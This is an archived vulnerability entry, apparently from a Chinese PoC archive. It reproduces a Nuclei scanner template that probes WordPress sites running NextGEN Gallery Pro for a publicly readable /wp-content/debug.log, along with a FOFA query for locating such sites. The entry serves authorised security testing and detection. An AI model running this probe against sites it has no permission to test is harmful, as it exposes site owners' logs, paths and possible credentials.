---
title: 'nextgen-gallery-pro-error-log: WordPress NextGEN Gallery Pro - Error Log Disclosure'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress NextGEN Gallery Pro
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/nextgen-gallery-pro-error-log.yaml
biupoc_url: https://poc.biu.life/ti/eNlN0BhfzjutrTpEWjv97l92lvMjZuBeHimfck_kXW_Bl5usherA3bhA7n1KA-GT9rBc60OQm1arPBtJtJCygXP5mMnKLP7You0hlmkcSkFW7EW669fmp4X6RWNM7c6vUEM
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-nextgen-gallery-pro-error-log-disclosure_28424
- https://s4e.io/tools/wordpress-nextgen-gallery-pro-error-log-disclosure-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/nextgen-gallery-pro-error-log.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-gallery-plugin-nextgen-gallery-nextgen-gallery-error-log-disclosure_28440
- https://s4e.io/tools/wordpress-gallery-plugin-nextgen-gallery-nextgen-gallery-error-log-disclosure-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20437595103
---

# nextgen-gallery-pro-error-log: WordPress NextGEN Gallery Pro - Error Log Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eNlN0BhfzjutrTpEWjv97l92lvMjZuBeHimfck_kXW_Bl5usherA3bhA7n1KA-GT9rBc60OQm1arPBtJtJCygXP5mMnKLP7You0hlmkcSkFW7EW669fmp4X6RWNM7c6vUEM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress NextGEN Gallery Pro
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The NextGEN Gallery Pro plugin for WordPress may expose debug/error log files that contain sensitive information including file paths, database queries, and potentially credentials. These log files are accessible without authentication.

## PoC

```yaml
id: nextgen-gallery-pro-error-log

info:
  name: WordPress NextGEN Gallery Pro - Error Log Disclosure
  author: ritikchaddha
  severity: medium
  description: |
    The NextGEN Gallery Pro plugin for WordPress may expose debug/error log files that contain sensitive information including file paths, database queries, and potentially credentials. These log files are accessible without authentication.
  reference:
    - https://wpscan.com/plugin/nextgen-gallery/
    - https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-nextgen-gallery-wordpress-gallery-information-disclosure-1-9-11/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-532
  metadata:
    verified: true
    fofa-query: body="/plugins/nextgen-gallery-pro"
  tags: wordpress,wp,wp-plugin,nextgen-gallery-pro,log,exposure,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    redirects: true
    matchers:
      - type: word
        part: body
        words:
          - "nextgen"
        internal: true

  - method: GET
    path:
      - "{{BaseURL}}/wp-content/debug.log"

    matchers:
      - type: dsl
        dsl:
          - 'regex("[[0-9]{2}-[a-zA-Z]{3}-[0-9]{4} [0-9]{2}:[0-9]{2}:[0-9]{2} [A-Z]{3}] PHP", body)'
          - 'contains_any(body, "PHP Warning:", "PHP Notice:", "Undefined array", "Undefined variable")'
          - 'status_code == 200'
        condition: and
# digest: 480a00453043021f6b97198613d60ba3db217cd091dc8716150b45da5ef65aa5ba2f7d93c584be02201553e85e807b91f3d0491cfca6561d4d08ccde173527f59b0071b042f2db70ab:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_nextgen-gallery-pro-error-log-wordpress-nextgen-gallery-pro-error-log-disclosure.yaml`](../../pocs/2026/2026_nextgen-gallery-pro-error-log-wordpress-nextgen-gallery-pro-error-log-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/nextgen-gallery-pro-error-log.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-nextgen-gallery-pro-error-log-disclosure_28424
- https://s4e.io/tools/wordpress-nextgen-gallery-pro-error-log-disclosure-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/nextgen-gallery-pro-error-log.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-gallery-plugin-nextgen-gallery-nextgen-gallery-error-log-disclosure_28440
- https://s4e.io/tools/wordpress-gallery-plugin-nextgen-gallery-nextgen-gallery-error-log-disclosure-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20437595103
